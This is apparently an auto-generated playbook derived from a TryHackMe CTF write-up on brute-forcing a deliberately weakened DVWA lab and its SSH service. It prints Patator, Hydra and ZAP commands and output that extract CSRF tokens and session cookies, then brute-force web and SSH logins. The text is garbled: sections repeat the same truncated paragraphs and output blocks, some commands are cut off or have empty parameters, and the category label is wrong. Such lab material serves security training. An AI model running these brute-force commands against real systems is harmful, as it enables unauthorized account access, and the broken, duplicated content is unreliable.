# Brute Force Heroes

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-49EB9470FC352D84`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Brute Force Heroes.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Brute%20Force%20Heroes.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `csrf`
**Platform:** Unknown
**Difficulty:** 

## Description

Start Machine Start the VM attached to this task . This will launch a modified version of the DVWA at MACHINE_IP . This is what we will be using to practice our brute forcing skills and tools against. It can take up to 5 minutes for the VM and associated service to launch, so give it a little room to breath. Go ahead and read the introduction below. Don't worry; we'll include a link in there for you too. Answer the questions below Start your engines! Sorry... VM!

## Concept

Start Machine Start the VM attached to this task . This will launch a modified version of the DVWA at MACHINE_IP . This is what we will be using to practice our brute forcing skills and tools against. It can take up to 5 minutes for the VM and associated service to launch, so give it a little room to breath. Go ahead and read the introduction below. Don't worry; we'll include a link in there for you too. Answer the questions below Start your engines! Sorry... VM!

## Objective

Reproduce the documented solution for Brute Force Heroes and recover the flag.

## Prerequisites

- Install: sudo apt install zaproxy

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Brute forcing - Patator
- Brute forcing - Patator (command 2)
- Brute forcing - Patator (command 3)
- Brute forcing - ZAP

## Tools

burpsuite, sqlmap, curl, python, file, tcpdump, hashcat, john, hydra, cyberchef

## Phases

### analysis: Brute forcing - Patator

So we tried with Burp Suite - But it turns out this isn't the right tool for this job. But it was still a great starting point, we were able to work out the request syntax (how the login request is formed), and we can use that information going forward to try a different tool. Now, this is a brute forcing room - So surely we'll use Hydra now, right? Nope! (You clearly didn't read the task name, by the way). It's Patator to the rescue! I've chosen Patator for a couple of reasons - One is that it'

Documented artifact:
patator http_fuzz method= \

url= \

body= \

header= \

-x quit:

**Expected:** ┌──(kali㉿kali)-[~/nappy/brutus]
└─$ IP={target_ip}

CSRF=$(curl -s -c dvwa.cookie "${IP}/login.php" | awk -F 'value=' '/user_token/ {print $2}' | cut -d "'" -f2)

SESSIONID=$(grep PHPSESSID dvwa.cookie | awk -F ' ' '{print $7}')

echo "The CSRF is: $CSRF"

echo "The PHPSESSID is: $SESSIONID"
The CSRF is: b7c6ba72c6648a4e5c1984c7d4002d5c
The PHPSESSID is: 2rhl30of3k02991eq3abftv2sm

┌──(kali㉿kali)-[~/Downloads]
└─$ nano user_bruteforce.txt               
                                                    
┌──(kali㉿kali)-[~/Downloads]
└─$ cat user_bruteforce.txt 
admin

patator http_fuzz method=POST --threads=64 timeout=10 url="http://{target_ip}/login.php" 0=/home/kali/Downloads/passwords.txt body="username=admin&password=<REDACTED_SECRET>" header="Cookie: PHPSESSID=2rhl30of3k02991eq3abftv2sm; security=impossible" -x ignore:fgrep!='Location:login.php'

or

┌──(kali㉿kali)-[~/Downloads]
└─$ CSRF=$(curl -s -c dvwa.cookie "http://1

### analysis: Brute forcing - Patator (command 2)

So we tried with Burp Suite - But it turns out this isn't the right tool for this job. But it was still a great starting point, we were able to work out the request syntax (how the login request is formed), and we can use that information going forward to try a different tool. Now, this is a brute forcing room - So surely we'll use Hydra now, right? Nope! (You clearly didn't read the task name, by the way). It's Patator to the rescue! I've chosen Patator for a couple of reasons - One is that it'

Documented artifact:
patator http_fuzz method=POST \

url="http://{target_ip}/login.php" \

body="username=admin&password=<REDACTED_SECRET>" \

header="Cookie: PHPSESSID=lq805gkohiamc501riahr6jltk; security=impossible" \

-x quit:fgrep!=login.php

**Expected:** ┌──(kali㉿kali)-[~/nappy/brutus]
└─$ IP={target_ip}

CSRF=$(curl -s -c dvwa.cookie "${IP}/login.php" | awk -F 'value=' '/user_token/ {print $2}' | cut -d "'" -f2)

SESSIONID=$(grep PHPSESSID dvwa.cookie | awk -F ' ' '{print $7}')

echo "The CSRF is: $CSRF"

echo "The PHPSESSID is: $SESSIONID"
The CSRF is: b7c6ba72c6648a4e5c1984c7d4002d5c
The PHPSESSID is: 2rhl30of3k02991eq3abftv2sm

┌──(kali㉿kali)-[~/Downloads]
└─$ nano user_bruteforce.txt               
                                                    
┌──(kali㉿kali)-[~/Downloads]
└─$ cat user_bruteforce.txt 
admin

patator http_fuzz method=POST --threads=64 timeout=10 url="http://{target_ip}/login.php" 0=/home/kali/Downloads/passwords.txt body="username=admin&password=<REDACTED_SECRET>" header="Cookie: PHPSESSID=2rhl30of3k02991eq3abftv2sm; security=impossible" -x ignore:fgrep!='Location:login.php'

or

┌──(kali㉿kali)-[~/Downloads]
└─$ CSRF=$(curl -s -c dvwa.cookie "http://1

### analysis: Brute forcing - Patator (command 3)

So we tried with Burp Suite - But it turns out this isn't the right tool for this job. But it was still a great starting point, we were able to work out the request syntax (how the login request is formed), and we can use that information going forward to try a different tool. Now, this is a brute forcing room - So surely we'll use Hydra now, right? Nope! (You clearly didn't read the task name, by the way). It's Patator to the rescue! I've chosen Patator for a couple of reasons - One is that it'

Documented artifact:
IP={target_ip}

  

CSRF=$(curl -s -c dvwa.cookie "${IP}/login.php" | awk -F 'value=' '/user_token/ {print $2}' | cut -d "'" -f2)

  

SESSIONID=$(grep PHPSESSID dvwa.cookie | awk -F ' ' '{print $7}')

  

echo "The CSRF is: $CSRF"

  

echo "The PHPSESSID is: $SESSIONID"

  

patator http_fuzz method=POST --threads=64 timeout=10 \

url="http://${IP}/login.php" \

0=passwords.txt \

body="username=admin&password=<REDACTED_SECRET>" \

header="Cookie: PHPSESSID=${SESSIONID}; security=impossible" \

-x quit:fgrep!=login.php

  

"username=admin&password=<REDACTED_SECRET>" header="Cookie: PHPSESSID=${SESSIONID}; security=impossible" -x quit:fgrep!=login.php

**Expected:** ┌──(kali㉿kali)-[~/nappy/brutus]
└─$ IP={target_ip}

CSRF=$(curl -s -c dvwa.cookie "${IP}/login.php" | awk -F 'value=' '/user_token/ {print $2}' | cut -d "'" -f2)

SESSIONID=$(grep PHPSESSID dvwa.cookie | awk -F ' ' '{print $7}')

echo "The CSRF is: $CSRF"

echo "The PHPSESSID is: $SESSIONID"
The CSRF is: b7c6ba72c6648a4e5c1984c7d4002d5c
The PHPSESSID is: 2rhl30of3k02991eq3abftv2sm

┌──(kali㉿kali)-[~/Downloads]
└─$ nano user_bruteforce.txt               
                                                    
┌──(kali㉿kali)-[~/Downloads]
└─$ cat user_bruteforce.txt 
admin

patator http_fuzz method=POST --threads=64 timeout=10 url="http://{target_ip}/login.php" 0=/home/kali/Downloads/passwords.txt body="username=admin&password=<REDACTED_SECRET>" header="Cookie: PHPSESSID=2rhl30of3k02991eq3abftv2sm; security=impossible" -x ignore:fgrep!='Location:login.php'

or

┌──(kali㉿kali)-[~/Downloads]
└─$ CSRF=$(curl -s -c dvwa.cookie "http://1

### analysis: Brute forcing - ZAP

Download Task Files Congratulations! Not only did you brute force the main login for the admin, but you did it while the security was set to "Impossible" - If this is your first time brute forcing be impressed with yourself, time for tea and medals all round. But we can't rest on our laurels for long. Remember, we were beaten at the first hurdle with a GUI tool. So let's see if we can't redeem ourselves in that area. Download the userlist.txt we've attached, and let's get started. This task will

Documented artifact:
┌──(kali㉿kali)-[~/Downloads]
└─$ owasp-zap          
Command 'owasp-zap' not found, but can be installed with:
sudo apt install zaproxy
Do you want to install it? (N/y)y

Using ZAP

size resp. body: 4275 bytes

Response
Welcome to the password protected area buster

Request
GET http://{target_ip}/vulnerabilities/brute/?username=buster&password=<REDACTED_SECRET> HTTP/1.1
Host: {target_ip}

### analysis: Brute forcing - SSH (Hydra + Patator)

You thought we were finished? Oh no! Not _just_ yet. We're having so much fun after all. Right? Right! The penultimate part of this lab is brute forcing the SSH for the VM itself. We don't know the username, but we do know the password - Sort of. We have set it to one of the two passwords that we have already recovered, but we have changed it to be in an _encoded_ format. So we have a couple of ways to approach this. We'll start with Hydra, it's the last tool we've yet to use after all. First th

**Expected:** ┌──(kali㉿kali)-[~/Downloads]
└─$ nano encoded_passwords.txt
                                                                                                                                        
┌──(kali㉿kali)-[~/Downloads]
└─$ cat encoded_passwords.txt
1qaz%40WSX
cmh5bWVzCgo=
MXFhekBXU1gK
3171617a405753580a
7268796d65730a

┌──(kali㉿kali)-[~/Downloads]
└─$ hydra -f -L userlist.txt -P encoded_passwords.txt {target_ip} -t 64 ssh -V 

[RE-ATTEMPT] target {target_ip} - login "tommyboy1" - pass "" - 480 of 439926 [child 3] (0/48)
[ATTEMPT] target {target_ip} - login "tommyboy1" - pass "1qaz%40WSX" - 481 of 439926 [child 8] (0/48)
[ATTEMPT] target {target_ip} - login "tommyboy1" - pass "cmh5bWVzCgo=" - 482 of 439926 [child 13] (0/48)
[ATTEMPT] target {target_ip} - login "tommyboy1" - pass "MXFhekBXU1gK" - 483 of 439926 [child 4] (0/48)
[RE-ATTEMPT] target {target_ip} - login "tommyboy1" - pass "1qaz%40WSX" - 483 of 439926 [child 8] (0/48)
[ATTEMPT] target {target_ip} - login

### analysis: Brute forcing - Hashes

Hash cracking? But I thought this was a brute force lab? Well, it is - Hash cracking is really a form of brute forcing. This isn't a hash cracking / algorithm room, but the basics you need to know: Hash functions are one-way functions. This means they are easy to compute and should be hard to reverse ( we won't go into things like SHAttered here, but it is worth looking at if you're interested) The same input will create the same output (we'll cover the use of salts further down the line) So as

**Expected:** ┌──(kali㉿kali)-[~/Downloads]
└─$ ssh tommyboy1@{target_ip}                             
The authenticity of host '{target_ip} ({target_ip})' can't be established.
ED25519 key fingerprint is SHA256:GurRyIjHyUB1YGz9jHxmy3jGVe3+BZg8pzG4y7H9HiM.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '{target_ip}' (ED25519) to the list of known hosts.
tommyboy1@{target_ip}'s password: 
<REDACTED_SECRET> to Ubuntu 20.04.2 LTS (GNU/Linux 5.4.0-80-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  System information as of Mon  6 Feb 00:16:10 UTC 2023

  System load:  0.0               Processes:             119
  Usage of /:   52.9% of 8.79GB   Users logged in:       0
  Memory usage: 31%               IPv4 address for eth0: {target_ip}
  Swap usage:   0%

 * Super-optimized for small spaces - rea

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Brute Force Heroes.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Brute%20Force%20Heroes.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
